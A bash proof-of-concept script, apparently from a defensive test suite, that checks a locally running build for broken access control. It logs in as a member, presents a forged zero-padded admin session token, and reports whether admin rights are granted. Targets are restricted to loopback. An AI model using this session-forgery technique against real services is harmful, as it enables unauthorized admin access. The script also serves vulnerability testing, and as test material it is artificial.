#!/usr/bin/env bash
# Blue case owasp-003: single-target PoC variant "zero_padded_forgery".
# Log in as a member, then present a zero-padded forged admin id.
#
# Usage: zero_padded_forgery.sh BASE_URL
# Attacks ONE already-running build once and prints exactly one line on stdout:
#   reproduced (exit 0) | not_reproduced (exit 1) | inconclusive (exit 2)
# Diagnostics go to stderr. Benign PoC only; loopback targets only
# (docs/RULES_OF_ENGAGEMENT.md).
set -uo pipefail
verdict() {
  case "$1" in
    reproduced) echo reproduced; exit 0 ;;
    not_reproduced) echo not_reproduced; exit 1 ;;
    *) echo inconclusive; exit 2 ;;
  esac
}
LOOPBACK_RE='^http://(127\.0\.0\.1|localhost|\[::1\]):[0-9]{1,5}/?$'
BASE="${1:-}"
if ! [[ "$BASE" =~ $LOOPBACK_RE ]]; then
  echo "variant: BASE_URL must be a loopback base URL, e.g. http://127.0.0.1:4001" >&2
  verdict inconclusive
fi
BASE="${BASE%/}"
Q="'"
# Any HTTP response (whatever the status) means the service is reachable.
up() { curl -s -o /dev/null --max-time 5 "$BASE/"; }
req() { curl -s --max-time 10 "$@"; }
up || verdict inconclusive
req -o /dev/null -X POST "$BASE/api/login" -H 'Content-Type: application/json' \
  -d '{"email":"mallory@acme.test","password":"mallory-pw"}' || verdict inconclusive
ATTACK=$(req -H 'Authorization: Bearer sess-01' "$BASE/api/me") || verdict inconclusive
echo "$ATTACK" | grep -q '"role":"admin"' && verdict reproduced
# No side effect: blocked only if the service is still reachable (not crashed).
up || verdict inconclusive
verdict not_reproduced
